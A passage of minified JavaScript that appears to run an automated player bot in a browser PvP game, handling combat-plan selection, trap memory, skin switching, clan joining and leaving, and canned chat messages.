    if (!trainBotEnabled || !Q || !Q.target || Q.target.id !== botTrainTargetId || Q.dist > 300) return;
    let Y = Number(J);
    if (!Number.isFinite(Y) || Y <= 0) Y = Date.now();
    if (Y - botLastBotChatAt < 620) return;
    if (Y - botTrainLastHintAt < 9800) return;
    let $ = Math.max(1, botTrainSamples), H = botTrainSpikeSamples / $, F = botTrainTrapSamples / $, G = "";
    if ($ < 6) G = Math.random() < .5 ? "use more spike" : "use more trap"; else if (H < .08 && F < .08) G = Math.random() < .5 ? "use more spike" : "use more trap"; else if (H + .05 < F) G = "use more spike"; else if (F + .05 < H) G = "use more trap"; else if ((H + F) / 2 < .12) G = Math.random() < .5 ? "use more spike" : "use more trap";
    if (!G) return;
    if (G === botTrainLastHintType && Y - botTrainLastHintAt < 2e4) return;
    if (v && v.MAX_CHAT_LENGTH) G = G.slice(0, v.MAX_CHAT_LENGTH);
    botTrainLastHintAt = Y, botTrainLastHintType = G, botLastBotChatAt = Y;
    w(new Uint8Array([z.iChat, ...new TextEncoder().encode(G)]))
}

function botTrySay1v1(Q, J) {
    if (!Q || !Q.target || Q.target.id === void 0 || Q.dist > 250) return;
    let Y = String(Q.target.id);
    if (botSaid1v1To[Y] && J - botSaid1v1To[Y] < 90000) return;
    if (J - botLastBotChatAt < 350) return;
    let $ = botScreenNickForTarget(Q);
    if (!$) return;
    let H = "1v1 " + $;
    if (v && v.MAX_CHAT_LENGTH) H = H.slice(0, v.MAX_CHAT_LENGTH);
    botSaid1v1To[Y] = J, botLastBotChatAt = J;
    w(new Uint8Array([z.iChat, ...new TextEncoder().encode(H)]))
}

function botTryLeaveClanForFight(Q, J, Y = !1, $ = !1) {
    if (!A || !MY || !Q || !Q.target || !A.clanName) return;
    if (!Y && Q.dist > 420) return;
    if (J - botLastClanLeaveAt < 1400) return;
    botLastClanLeaveAt = J;
    if ($) botRejoinAfterFight = !1, botRejoinTargetId = -1, botRejoinPendingSince = 0, botRejoinOutRangeSince = 0, botBodyguardFreeChaseUntil = Math.max(botBodyguardFreeChaseUntil, J + 2600); else botRejoinAfterFight = !0, botRejoinTargetId = Q.target && Q.target.id !== void 0 ? Q.target.id : -1, botRejoinPendingSince = J, botRejoinOutRangeSince = 0;
    try {
        if (typeof I0 !== "undefined" && I0 && !I0.classList.contains("active")) I0.click(r)
    } catch (H) {
    }
    w(new Uint8Array([z.iClanLeave]));
    fQ(!1)
}

function botAdjustEyeLearn(Q) {
    let J = Number(Q);
    if (!Number.isFinite(J) || J === 0) return !1;
    let Y = Math.max(-10, Math.min(28, Math.round(botEyeLearn + J)));
    if (Y === botEyeLearn) return !1;
    botEyeLearn = Y;
    return !0
}

function botEyeEquipCooldownMs(Q) {
    if (Q === void 0 || Q === null) Q = Date.now();
    let J = Math.max(-10, Math.min(28, botEyeLearn || 0)), Y = 0, $ = 0, H = 0;
    if (A) for (let F in botEnemyTrapMemory) {
        let G = botEnemyTrapMemory[F];
        if (!G || Q - (G.seenAt || 0) > 12000) continue;
        H++;
        let q = Math.hypot((G.x || 0) - A.x, (G.y || 0) - A.y);
        if (q < 360) Y++;
        if ((G.freshUntil || 0) > Q) $++
    }
    let F = 0;
    if (A && jJ && jJ.length) for (let G = 0; G < jJ.length; G++) {
        let q = jJ[G];
        if (!q || q.isDead || q.type !== V.trap || botIsOwnHazard(q)) continue;
        if (Math.hypot(q.x - A.x, q.y - A.y) <= 520) F++
    }
    let G = !!(A && (pvpBotEnabled || Q < botForcedPvpUntil || botTrackedEnemyId !== -1)),
        q = Math.max(0, J) * .55 + Y * 1.4 + $ * 1.1 + F * 1.2 + H * .25 + (G ? 1.2 : 0),
        K = 25000 - Math.min(22400, q * 1620);
    return Math.max(30000, Math.min(45000, Math.round(K + 14000)))
}

function botUpdateEnemyTrapMemory(Q, J = !1) {
    if (!A) return 0;
    let Y = 0;
    for (let $ in botEnemyTrapMemory) {
        let H = botEnemyTrapMemory[$];
        if (!H || !Number.isFinite(H.seenAt) || Q - H.seenAt > 12000) delete botEnemyTrapMemory[$]
    }
    for (let $ = 0; $ < jJ.length; $++) {
        let H = jJ[$];
        if (!H || H.isDead || H.type !== V.trap) continue;
        if (botIsOwnHazard(H)) continue;
        let F = Math.hypot(H.x - A.x, H.y - A.y);
        if (F > 980) continue;
        let G = H.id !== void 0 ? String(H.id) : "x:" + (H.x | 0) + ":y:" + (H.y | 0), q = botEnemyTrapMemory[G];
        if (!q) q = botEnemyTrapMemory[G] = {x: H.x, y: H.y, seenAt: Q, freshUntil: J ? Q + 10000 : Q + 4500}, J && Y++; else q.x = H.x, q.y = H.y, q.seenAt = Q, q.freshUntil = Math.max(q.freshUntil || 0, Q + (J ? 8500 : 3500))
    }
    return Y
}

function botShouldUseEyeSkin(Q, J = null) {
    if (!A || !MY) return !1;
    if (Q === void 0 || Q === null) Q = Date.now();
    let Y = J && J.target ? J : botNearestPvpTarget(), $ = !!(Y && Y.target && Y.dist < 720),
        H = !!($ || botTrackedEnemyId !== -1 || pvpBotEnabled || Q < botForcedPvpUntil);
    if (!H) return !1;
    let F = Math.max(-10, Math.min(28, botEyeLearn || 0)),
        G = Math.max(0, F) * 1.5 + Math.max(0, botTrapBreakLearn - 3) * 1.3 + Math.max(0, botDangerLearn - 3) * 0.9,
        q = $ ? Y.nx : botWanderX, K = $ ? Y.ny : botWanderY, B = Math.hypot(q, K) || 1;
    if (Math.abs(q) + Math.abs(K) > .01) q /= B, K /= B; else q = 0, K = 0;
    let W = A.x + q * (136 + Math.min(54, G * 1.1)), M = A.y + K * (136 + Math.min(54, G * 1.1)),
        N = Number.POSITIVE_INFINITY, O = Number.POSITIVE_INFINITY, P = 0, X = 148 + Math.min(90, G * 1.1),
        U = 98 + Math.min(72, G * 0.9), L = 300 + Math.min(120, G * 1.3);
    for (let T = 0; T < jJ.length; T++) {
        let D = jJ[T];
        if (!D || D.isDead || D.type !== V.trap) continue;
        if (botIsOwnHazard(D)) continue;
        let C = Math.hypot(D.x - A.x, D.y - A.y);
        if (C < N) N = C;
        if (C < L) P++;
        let E = Number.POSITIVE_INFINITY;
        if (q !== 0 || K !== 0) {
            E = Math.hypot(D.x - W, D.y - M);
            if (E < O) O = E
        }
        if (C < X || E < U) return !0
    }
    let T0 = 0;
    for (let D0 in botEnemyTrapMemory) {
        let C0 = botEnemyTrapMemory[D0];
        if (!C0) continue;
        if (Q - (C0.seenAt || 0) > 12000) continue;
        let E0 = Math.hypot(C0.x - A.x, C0.y - A.y), u0 = Math.hypot(C0.x - W, C0.y - M);
        if (E0 < N) N = E0;
        if (u0 < O) O = u0;
        if (E0 < L) P++;
        if ((C0.freshUntil || 0) > Q) T0++;
        if (E0 < X || u0 < U) return !0
    }
    if (P >= (F >= 8 ? 2 : 3) && (N < 320 || O < 220)) return !0;
    if (botInTrapSince && Q - botInTrapSince < 1800) return !0;
    if (botTrapBreakLearn >= 4 && (N < 300 + Math.max(0, F) * 5 || O < 190 + Math.max(0, F) * 4)) return !0;
    let T = Math.max(0.08, Math.min(0.42, 0.12 + Math.max(0, F) * 0.01 + Math.max(0, botTrapBreakLearn - 3) * 0.02 + Math.max(0, botDangerLearn - 3) * 0.012));
    if ((N < 460 || O < 330 || P >= 2 || T0 > 0) && Math.random() < T) return !0;
    return !1
}

function botSkinIndexByName(Q) {
    if (!Q || typeof RJ === "undefined" || !RJ || !RJ.length) return -1;
    for (let J = 0; J < RJ.length; J++) if (RJ[J] && RJ[J].name === Q) return J;
    return -1
}

function botEmpSkinIndex() {
    return botSkinIndexByName("EMP")
}

function botTryEquipEmpSkin(Q) {
    if (!A || !MY) return;
    if (A.skin && A.skin.name === "EMP") return;
    if (Q - botLastEmpEquipAt < 900) return;
    let J = botEmpSkinIndex();
    if (J < 0) return;
    if (A.skin && A.skin.name === "Eye") botLastEyeUnequipAt = Q, botEyeScanUntil = 0;
    botLastEmpEquipAt = Q;
    if (typeof M0 !== "undefined" && M0 && typeof uQ !== "undefined" && uQ && !uQ.classList.contains("show")) try {
        M0.click(r)
    } catch (Y) {
    }
    try {
        w(new Uint8Array([z.iChangeSkin, J + 1]))
    } catch (Y) {
    }
    try {
        if (typeof qY !== "undefined" && qY && qY[J]) {
            let Y = qY[J].querySelector(".equip-btn");
            if (Y && Y.style.display !== "none") Y.click(r)
        }
    } catch (Y) {
    }
    if (typeof M0 !== "undefined" && M0 && typeof uQ !== "undefined" && uQ && uQ.classList.contains("show")) try {
        M0.click(r)
    } catch (Y) {
    }
}

function botTryEquipEyeSkin(Q) {
    if (!A || !MY) return;
    if (A.skin && A.skin.name === "Eye") return;
    let J = botEyeEquipCooldownMs(Q);
    if (Q - botLastEyeUnequipAt < J) return;
    let Y = botSkinIndexByName("Eye");
    if (Y < 0) return;
    botLastEyeEquipAt = Q, botEyeScanUntil = Q + 650;
    if (typeof M0 !== "undefined" && M0 && typeof uQ !== "undefined" && uQ && !uQ.classList.contains("show")) try {
        M0.click(r)
    } catch ($) {
    }
    try {
        w(new Uint8Array([z.iChangeSkin, Y + 1]))
    } catch ($) {
    }
    try {
        if (typeof qY !== "undefined" && qY && qY[Y]) {
            let $ = qY[Y].querySelector(".equip-btn");
            if ($ && $.style.display !== "none") $.click(r)
        }
    } catch ($) {
    }
    if (typeof M0 !== "undefined" && M0 && typeof uQ !== "undefined" && uQ && uQ.classList.contains("show")) try {
        M0.click(r)
    } catch ($) {
    }
}

function botTryFallbackFromEmpSkin(Q, J = !1) {
    if (!A || !MY) return;
    let Y = !!(A.skin && A.skin.name === "EMP"), $ = !!(A.skin && A.skin.name === "Tail"), H = !!(A.skin && A.skin.name === "Eye");
    if ($) return;
    if (!J && H && Q < botEyeScanUntil) return;
    if (Q - botLastEmpFallbackAt < (J ? 240 : 900)) return;
    botLastEmpFallbackAt = Q;
    if (Y) try {
        w(new Uint8Array([z.iChangeSkin, 0]))
    } catch (Z) {
    }
    let Z = botSkinIndexByName("Tail");
    if (Z < 0) return;
    try {
        w(new Uint8Array([z.iChangeSkin, Z + 1]))
    } catch (b0) {
    }
    try {
        if (typeof qY !== "undefined" && qY && qY[Z]) {
            let b0 = qY[Z].querySelector(".equip-btn");
            if (b0 && b0.style.display !== "none") {
                if (typeof M0 !== "undefined" && M0 && typeof uQ !== "undefined" && uQ && !uQ.classList.contains("show")) M0.click(r);
                b0.click(r)
            }
        }
    } catch (b1) {
    }
    if (H) botLastEyeUnequipAt = Q, botEyeScanUntil = 0;
    if (typeof M0 !== "undefined" && M0 && typeof uQ !== "undefined" && uQ && uQ.classList.contains("show")) try {
        M0.click(r)
    } catch (b2) {
    }
}

function botClanPlayerCount(Q) {
    if (!Q) return 0;
    let J = Number(Q.playerCount);
    if (!Number.isFinite(J)) {
        let Y = Q.playerCountEl ? String(Q.playerCountEl.textContent || "") : "", $ = Y.match(/\d+/);
        J = $ ? parseInt($[0], 10) : 0
    }
    return Math.max(0, J | 0)
}

function botLargestClanIndex() {
    if (!FJ || FJ.length === 0) return -1;
    let Q = -1, J = -1;
    for (let Y = 0; Y < FJ.length; Y++) {
        let $ = FJ[Y];
        if (!$) continue;
        let H = botClanPlayerCount($);
        if (H > J) J = H, Q = Y
    }
    return Q
}

function botClanIndexByName(Q) {
    if (!Q || !FJ || FJ.length === 0) return -1;
    let J = String(Q).trim();
    if (!J) return -1;
    let Y = J.toLowerCase(), $ = -1, H = -1, F = -1, G = -1;
    for (let q = 0; q < FJ.length; q++) {
        let K = FJ[q];
        if (!K || !K.clanName) continue;
        let B = String(K.clanName).trim();
        if (!B) continue;
        let W = botClanPlayerCount(K);
        if (B === J && W > H) H = W, $ = q;
        if (B.toLowerCase() === Y && W > G) G = W, F = q
    }
    if ($ !== -1) return $;
    return F
}

function botTryJoinClanByName(Q) {
    if (!Q || !botControlEnabled || !MY) return !1;
    let J = String(Q).trim();
    if (!J) return !1;
    if (A && A.clanName && A.clanName === J) return !0;
    if (typeof e5 === "function" && e5()) return !1;
    let Y = !!(typeof I0 !== "undefined" && I0 && I0.classList.contains("active"));
    if (!Y) try {
        I0.click(r), Y = !0
    } catch ($) {
    }
    let $ = botClanIndexByName(J);
    if ($ === -1) return !1;
    t5($);
    return !0
}

function botAutoJoinLargestClanAfterDeath(Q = 0, J = !1) {
    if (!botControlEnabled || !MY) return;
    if (typeof e5 === "function" && e5()) return;
    if (A && A.clanName) return;
    let Y = !!(typeof I0 !== "undefined" && I0 && I0.classList.contains("active"));
    if (!Y) try {
        I0.click(r), Y = !0, J = !0
    } catch ($) {
    }
    let $ = botLargestClanIndex();
    if ($ !== -1) {
        t5($);
        return
    }
    if (Q < 6) {
        setTimeout(() => {
            botAutoJoinLargestClanAfterDeath(Q + 1, J)
        }, 180);
        return
    }
    if (J && Y) try {
        I0.click(r)
    } catch (H) {
    }
}

function botScheduleClanJoinAfterDeath(Q = 3000) {
    if (botDeathClanJoinTimer) clearTimeout(botDeathClanJoinTimer), botDeathClanJoinTimer = null;
    if (!botControlEnabled) return;
    botDeathClanJoinTimer = setTimeout(() => {
        botDeathClanJoinTimer = null, botAutoJoinLargestClanAfterDeath()
    }, Math.max(0, Q | 0))
}

function botTryRejoinClanAfterFight(Q, J, Y = !1) {
    if (!botRejoinAfterFight || !botControlEnabled || !MY) return;
    if (A && A.clanName) {
        botRejoinAfterFight = !1, botRejoinTargetId = -1, botRejoinPendingSince = 0, botRejoinOutRangeSince = 0;
        return
    }
    if (botDeathClanJoinTimer) return;
    if (Q - botRejoinPendingSince < 900) return;
    let $ = null;
    if (botRejoinTargetId !== -1) $ = botFindPlayerRawById(botRejoinTargetId);
    let H = !!($ && $.isDead), F = !!($ && !$.isDead && Math.hypot($.x - A.x, $.y - A.y) <= 560);
    if (F || Y) {
        botRejoinOutRangeSince = 0;
        return
    }
    if (H) {
        botRejoinAfterFight = !1, botRejoinTargetId = -1, botRejoinPendingSince = 0, botRejoinOutRangeSince = 0;
        botScheduleClanJoinAfterDeath(450)
        return
    }
    if (!botRejoinOutRangeSince) botRejoinOutRangeSince = Q;
    if (Q - botRejoinOutRangeSince >= 5000) {
        botRejoinAfterFight = !1, botRejoinTargetId = -1, botRejoinPendingSince = 0, botRejoinOutRangeSince = 0;
        botScheduleClanJoinAfterDeath(450)
    }
}

function botChoosePvpPlan(J, Q = Date.now(), Y = "none", $0 = "none") {
    if (!A || !J) return "balanced";
    if (Q - botStrafeAt > 650) botStrafeAt = Q, botStrafe = Math.random() > 0.5 ? 1 : -1;
    let $ = A.health || 1, H = J.target ? J.target.health || 1 : 1, F = J.target && J.target.item ? J.target.item.name || "" : "",
        G = F.includes("Musket"), q = J.dist < 170, K = J.dist > 280, B = ["balanced", "pressure", "control", "spike_rush", "trapper"],
        W0 = J.target && J.target.id !== void 0 ? botEnemySkillBias(J.target.id) : 0;
    if (K) B.push("boost_chase");
    if (G) B.push("anti_ranged");
    if (H < .42) B.push("finish");
    if ($ < .58) B.push("defensive");
    if (botFightFailStreak >= 2) B.push("reset");
    let W = Object.create(null), M = [];
    for (let N = 0; N < B.length; N++) {
        let O = B[N];
        if (W[O]) continue;
        W[O] = 1, M.push(O)
    }
    if (M.length === 0) return "balanced";
    let bPlanFightActive = !!(J && J.dist < 620), N = bPlanFightActive || Q >= botPlanAt || botPlan === "none" || botFightFailStreak >= 2 || Math.random() < Math.max(.08, Math.min(.32, .08 + Math.max(0, -botFightOutcomeEma) * .2));
    if (!N) return botPlan;
    let O = M[0], b0 = -1e9, b1 = Y && Y !== "none" ? Y : "pvp", enemyPlanBlend = .24,
        bVarSpike = botActionMemoryBias(b1, "spike"), bVarTrap = botActionMemoryBias(b1, "trap"),
        bVarBoost = botActionMemoryBias(b1, "boost"), bVarMusket = botActionMemoryBias(b1, "musket"),
        bVarSword = botActionMemoryBias(b1, "sword"), bVarRepeatPenalty = Math.max(0, botFightSpikeCount - 1) * .55 + Math.max(0, botFightTrapCount - 2) * .2,
        bNNPlanEval = botNNEvaluateDecision(J, Q, b1, $0, {phase: "plan", enemyNearTrap: !!botEnemyNearTrap(J, 62)});
    for (let b2 = 0; b2 < M.length; b2++) {
        let b3 = M[b2], b4 = b1 + "|plan:" + b3, b5 = botUtilityLearnBias(b4), b6 = botUtilitySeenCount(b4),
            b7 = Math.max(0, 2.2 - b6 * .16), b8 = Math.max(0, -botFightOutcomeEma),
            b9 = b5 + b7 * (botFightFailStreak >= 2 ? 1 : .42 + b8 * .18),
            c0 = $0 && $0 !== "none" ? botEnemyStyleLearnBias($0 + "|plan:" + b3) : 0;
        if (botPlan === b3) b9 -= .65 + bVarRepeatPenalty * .22;
        if (c0) b9 += c0 * (.34 * enemyPlanBlend);
        if (W0 > 0 && (b3 === "defensive" || b3 === "control" || b3 === "trapper")) b9 += Math.min(2.4 * enemyPlanBlend, W0 * (.18 * enemyPlanBlend));
        if (b3 === "pressure" && q) b9 += 2;
        if (b3 === "spike_rush" && q) b9 += .35;
        if (b3 === "trapper" && (J.dist > 120 || botFightTrapCount < botFightSpikeCount)) b9 += 1;
        if (b3 === "boost_chase" && K) b9 += 2;
        if (b3 === "anti_ranged" && G) b9 += 2;
        if (b3 === "finish" && H < .45) b9 += 2;
        if (b3 === "defensive" && $ < .72) b9 += 2;
        if (b3 === "reset" && botFightFailStreak >= 2) b9 += 2;
        if (b3 === "control" && !q && J.dist < 260) b9 += 1;
        if (b3 === "spike_rush") b9 -= 1.35 + Math.max(0, bVarSpike) * .42 + bVarRepeatPenalty * .66;
        if (b3 === "trapper") b9 -= Math.max(0, bVarTrap) * .12;
        if (b3 === "boost_chase") b9 += Math.max(0, bVarBoost) * .2 + bVarRepeatPenalty * .26;
        if (b3 === "anti_ranged") b9 += Math.max(0, bVarMusket) * .3 + bVarRepeatPenalty * .34;
        if (b3 === "control") b9 += Math.max(0, bVarMusket) * .16 + Math.max(0, bVarSword) * .1;
        if (b3 === "pressure") b9 += Math.max(0, bVarSword) * .12;
        if (bNNPlanEval && bNNPlanEval.plans && bNNPlanEval.plans[b3] !== void 0) b9 += Math.max(-3.8, Math.min(3.8, bNNPlanEval.plans[b3] * 2.9));
        if (b9 > b0 || b9 === b0 && Math.random() < .35) b0 = b9, O = b3
    }
    let b2 = bPlanFightActive ? 0 : Math.max(.04, Math.min(.28, .1 + botFightFailStreak * .015 + Math.max(0, -botFightOutcomeEma) * .1));
    if (Math.random() < b2) {
        let b3 = [];
        for (let b4 = 0; b4 < M.length; b4++) {
            let b5 = M[b4], b6 = b1 + "|plan:" + b5, b7 = botUtilitySeenCount(b6), b8 = botUtilityLearnBias(b6),
                b9 = Math.max(0, 2.6 - b7 * .18), c0 = $0 && $0 !== "none" ? botEnemyStyleLearnBias($0 + "|plan:" + b5) : 0;
            if (c0) b9 += c0 * (.28 * enemyPlanBlend);
            b3.push({plan: b5, score: b8 + b9 + Math.random() * .35})
        }
        b3.sort((c0, c1) => c1.score - c0.score);
        let b4 = Math.max(1, Math.min(2, b3.length));
        O = b3[Math.floor(Math.random() * b4)].plan
    }
    botPlan = O, botPlanAt = Q + 850 + Math.floor(Math.random() * 700);
    return botPlan
}

function botTick() {
    if (!MY || !A) return;
    let Q = Date.now();
    botWaterTrackingBypass = !1, botWaterFightAvoid = !1;
    let botResTotal = (UQ | 0) + (ZQ | 0) + (VQ | 0) + (vJ | 0);
    if (botLastResTotal > 0 && botResTotal === 0 && Q - botLastResZeroDeathAt > 2200) {
        botLastResZeroDeathAt = Q;
        botScheduleClanJoinAfterDeath(3000)
    }
    botLastResTotal = botResTotal;
    botPruneRecentTargets(Q);
    if (botOwnTraps.length > 0) botOwnTraps = botOwnTraps.filter((J) => Q < J.until);
    if (botOwnSpikes.length > 0) botOwnSpikes = botOwnSpikes.filter((J) => Q < J.until);
    botEvaluatePvpActions(Q);
    botLearnFromSpike(Q);
    botLearnFromTrap(Q);
    botLearnFromMusket(Q);
    botLearnFromHeal(Q);
    botLearnFromBoostSpike(Q);
    botLearnFromDanger(Q);
    botBountyTick(Q);
    let botBodyguardActive = botBodyguardModeActive(), botBodyguardProtectTarget = botBodyguardUpdateProtectTarget(Q),
        botBountyHuntActive = !!(bountyBotEnabled && !botBodyguardActive && botBountyContract && botBountyContract.state === "active"),
        botBountyStrictIdle = !!(bountyBotEnabled && !botBodyguardActive && !botBountyHuntActive);
    if (botBountyStrictIdle && (botTrackedEnemyId !== -1 || botForcedPvpUntil > 0 || botMultiThreatId !== -1 || botWaterTrackingBypass || botWaterFightAvoid)) {
        botTrackedEnemyId = -1, botTrackedLostUntil = 0, botTrackedEnemyAt = 0, botTrackedEnemyVx = 0, botTrackedEnemyVy = 0;
        botForcedPvpUntil = 0;
        botMultiThreatId = -1, botMultiThreatSwitchAt = 0;
        botWaterTrackingBypass = !1, botWaterFightAvoid = !1
    }
    botContinuousMemoryTick(Q);
    let botEyeEquippedNow = !!(A.skin && A.skin.name === "Eye"), botNewEnemyTraps = botUpdateEnemyTrapMemory(Q, botEyeEquippedNow),
        botSkinTarget = botBountyStrictIdle || botBodyguardActive ? null : botNearestPvpTarget(), botEmpCannonThreat = botNearbyCannonThreat(760),
        botEmpSniperThreat = botNearbyEnemySniperThreat(780), botEmpCannonNow = botEmpCannonThreat.count > 0,
        botEmpThreatNow = botEmpCannonNow || botEmpSniperThreat.count > 0, botEyeScanActive = botEyeEquippedNow && Q < botEyeScanUntil,
        botSkinViewScale = A.skin && A.skin.viewScale === 2 ? 1.2 : 1,
        botSkinQuarterDist = Math.max(130, Math.min(v.SCREEN_WIDTH_REF * botSkinViewScale, v.SCREEN_HEIGHT_REF * botSkinViewScale) / 6),
        botSkinRunAwayVel = botSkinTarget && botSkinTarget.target && botSkinTarget.target.id === botTrackedEnemyId ? botTrackedEnemyVx * botSkinTarget.nx + botTrackedEnemyVy * botSkinTarget.ny : 0,
        botSkinEnemyRunningAway = !!(botSkinTarget && botSkinTarget.target && (botSkinRunAwayVel > (botSkinTarget.target.isSnow ? .052 : .068) || botSkinTarget.dist > 210 && botSkinRunAwayVel > .038)),
        botSkinSpeedGap = !!(botSkinTarget && (pvpBotEnabled || Q < botForcedPvpUntil || botTrackedEnemyId !== -1) && botSkinTarget.dist > Math.max(150, botSkinQuarterDist - 8)),
        botTailSpeedNeed = !botEmpThreatNow && (botSkinEnemyRunningAway || botSkinSpeedGap || botTrackedEnemyId !== -1 && botTrackedLostUntil > Q && (pvpBotEnabled || Q < botForcedPvpUntil)),
        botBountyWatchMode = !!(bountyBotEnabled && !botEmpThreatNow && !botEyeEquippedNow),
        botTrapVisionWanted = !botEmpThreatNow && botShouldUseEyeSkin(Q, botSkinTarget),
        botNeedEyeSkin = !!((botTrapVisionWanted || botBountyWatchMode) && !botTailSpeedNeed),
        botTailSkinMode = !botEmpThreatNow && (botTailSpeedNeed || !botNeedEyeSkin && !botEyeScanActive);
    if (botEyeEquippedNow && botNewEnemyTraps > 0 && Q - botLastEyeLearnAt > 1200) {
        botLastEyeLearnAt = Q;
        if (botAdjustEyeLearn(1)) botSaveSpikeMemory()
    }
    if (botEmpThreatNow && (!botHadRangedThreat || Q - botLastEmpEquipAt > 1200)) botTryEquipEmpSkin(Q); else if (botNeedEyeSkin) botTryEquipEyeSkin(Q); else if (botTailSkinMode) botTryFallbackFromEmpSkin(Q, botTailSpeedNeed);
    botHadRangedThreat = botEmpThreatNow;
    if (botTrackedEnemyId !== -1) {
        if (botIsRecentTarget(botTrackedEnemyId, Q)) botTrackedEnemyId = -1, botTrackedLostUntil = 0, botTrackedEnemyAt = 0, botTrackedEnemyVx = 0, botTrackedEnemyVy = 0; else {
            let z = botFindPlayerRawById(botTrackedEnemyId);
            if (z && z.isDead) {
                botMarkRecentTarget(botTrackedEnemyId, Q, 26000), botTrackedEnemyId = -1, botTrackedLostUntil = 0, botTrackedEnemyAt = 0, botTrackedEnemyVx = 0, botTrackedEnemyVy = 0
            }
        }
    }
    if (botBodyguardActive) botRoutine = "none"; else if (botRoutine === "place_trap" || botRoutine === "seek_trap" || botRoutine === "sit" || botRoutine === "post_wander") botRoutine = "none";
    let botBodyguardThreatNow = botBodyguardActive ? botBodyguardThreatTarget(botBodyguardProtectTarget, Q) : null,
        J = botBodyguardActive ? botBodyguardThreatNow : botBountyStrictIdle ? null : botScreenVisionEnabled ? botNearestEnemy(!0) : botNearestPvpTarget(),
        botBountyTargetNow = !botBodyguardActive && botBountyHuntActive ? botBountyCurrentTarget(Q) : null,
        botTrainModeLock = !!(trainBotEnabled && !botBodyguardActive && !botBountyHuntActive),
        botTrainTargetNow = botTrainModeLock ? botTrainTargetVector(Q) : null;
    if (!botBodyguardActive && botBountyHuntActive) {
        if (botBountyTargetNow) J = botBountyTargetNow; else J = botBountyLastSeenVector(Q)
    }
    if (botTrainModeLock) if (botTrainTargetNow && botTrainTargetNow.target) {
        J = botTrainTargetNow, botTrackedEnemyId = botTrainTargetNow.target.id, botTrackedLostUntil = Math.max(botTrackedLostUntil, Q + 2800), botForcedPvpUntil = Math.max(botForcedPvpUntil, Q + 1800), botTrainObserveTarget(botTrainTargetNow, Q), botTrainMaybeCoach(botTrainTargetNow, Q)
    } else J = null;
    let botVisionNow = botUpdateScreenVision(Q, J), botVisionLock = botVisionHasLock(Q, J);
    let botPrevHpNow = Math.max(0, Math.min(1, Number(botPrevHealth) || 1)),
        Y = A.health || 1, botDamageNow = Math.max(0, botPrevHpNow - Y), $ = botDamageNow > 0.015,
        botCrossedBelowHalf = botPrevHpNow >= .5 && Y < .5;
    if (botCrossedBelowHalf) botLearnFromLowHpDrop(Q, J, "pvp", "none", botDamageNow);
    let botAliveNow = Y > 0.02;
    if (botWasAlive && !botAliveNow) {
        botDeathTrace = [];
        let botDeathStatsChanged = !1;
        if (botStatBump("fightsLogged", 1)) botDeathStatsChanged = !0;
        if (botStatBump("fightLoseSamples", 2)) botDeathStatsChanged = !0;
        if (botDeathStatsChanged) botSaveSpikeMemory();
        if (botBoostTempAutoAttack) botSetAutoAttack(!1), botBoostTempAutoAttack = !1;
        botMarkRecentTarget(botTrackedEnemyId, Q, 30000), botMarkRecentTarget(botFightUtilityTargetId, Q, 30000), botTrackedEnemyId = -1, botTrackedLostUntil = 0, botTrackedEnemyAt = 0, botTrackedEnemyVx = 0, botTrackedEnemyVy = 0, botAimSmoothX = 0, botAimSmoothY = 0, botFightUtilityTargetId = -1, botFightTrapCount = 0, botFightSpikeCount = 0, botSpikeEvalUntil = 0, botTrapEvalUntil = 0, botMusketEvalUntil = 0, botSpikeEvalContext = "", botTrapEvalContext = "", botMusketEvalContext = "", botMusketEvalTargetId = -1, botMusketEvalTargetHealth = 1, botMusketEvalDist = 0, botMusketShotAt = 0, botMusketFailStreak = 0, botBoostRideUntil = 0, botBoostRideX = 0, botBoostRideY = 0, botBoostPadX = 0, botBoostPadY = 0, botBoostPadUntil = 0, botBoostSpikeEvalUntil = 0, botBoostSpikeEvalStartHealth = 1, botMultiThreatId = -1, botMultiThreatSwitchAt = 0, botLastBatAt = 0, botBatKnockUntil = 0, botLastTrapSwordAt = 0, botTrapRingLock = "", botTrapRingLockTargetId = -1, botTrapSniperPlan = !1, botTrapSniperTargetId = -1, botTrapSniperPlaced = 0, botLastTrapSniperAt = 0, botBoostTempAutoAttack = !1, botRejoinAfterFight = !1, botRejoinTargetId = -1, botRejoinPendingSince = 0, botRejoinOutRangeSince = 0, botLastSpikeCirclePenaltyAt = 0, botLastEmpFallbackAt = 0, botLastEyeEquipAt = 0, botLastEyeLearnAt = 0, botHadRangedThreat = !1;
        botLastEyeUnequipAt = 0, botEyeScanUntil = 0, botEnemyTrapMemory = Object.create(null), botPostTrapSwordUntil = 0;
        botEnemyNoHealSince = 0, botEnemyNoHealTargetId = -1, botEnemyNoHealConfirmedUntil = 0;
        botFightUnderperformSince = 0, botFightLastPenaltyAt = 0, botFightMistakeLearnAt = 0, botFightSuccessStreak = 0, botFightFailStreak = 0;
        botContinuousDamageTargetId = -1, botContinuousDamageUntil = 0, botContinuousDamageAccum = 0, botContinuousDamageStreak = 0, botContinuousDamageLastAt = 0, botContinuousDamageRewardAt = 0
        botDeathTrace = [], botLastDeathTraceAt = 0;
        botActionPending = [], botActionLastRecordAt = 0, botActionLastRecordKey = "";
        botMinimaxCache = Object.create(null), botMinimaxCacheAt = 0, botMinimaxSweepAt = 0, botMinimaxLastDecision = null, botMinimaxLastDecisionAt = 0, botMinimaxLastTrainAt = 0, botMinimaxLiveEvalKey = "", botMinimaxLiveEvalAt = 0, botMinimaxLiveEvalResult = null;
        botLastClanKickAt = 0;
        if (botBodyguardProtectId !== -1) botBodyguardAvoidProtectId = botBodyguardProtectId;
        botClearBodyguardTarget()
    }
    botWasAlive = botAliveNow;
    if (!botBountyStrictIdle && $ && J && J.dist < 360 && (!botScreenVisionEnabled || botVisionLock || botBountyHuntActive)) botForcedPvpUntil = Q + 8000, botRoutine = "none";
    if (!botBodyguardActive && botBountyHuntActive) botForcedPvpUntil = Math.max(botForcedPvpUntil, Q + 1200), botRoutine = "none";
    botPrevHealth = Y;
    let botInFight = !!(J && (pvpBotEnabled || Q < botForcedPvpUntil) && J.dist < 520 && (!botScreenVisionEnabled || botVisionLock || botBountyHuntActive));
    if (botInFight && Q - botLastLearnStatsPvpAt > 950) {
        botLastLearnStatsPvpAt = Q;
        if (botStatBump("pvpTicks", 1) && Q - botLastMemorySaveAt > 1600) botSaveSpikeMemory()
    }
    if (botInFight) {
        if (!cQ) botSetAutoAttack(!0), botBoostTempAutoAttack = !0
    } else if (botBoostTempAutoAttack && Q >= botBoostRideUntil && botPlaceHoldType !== "boost") {
        botSetAutoAttack(!1), botBoostTempAutoAttack = !1
    }
    if (Q >= botBoostRideUntil) botBoostPadUntil = 0;
    botTryRejoinClanAfterFight(Q, J, botInFight);
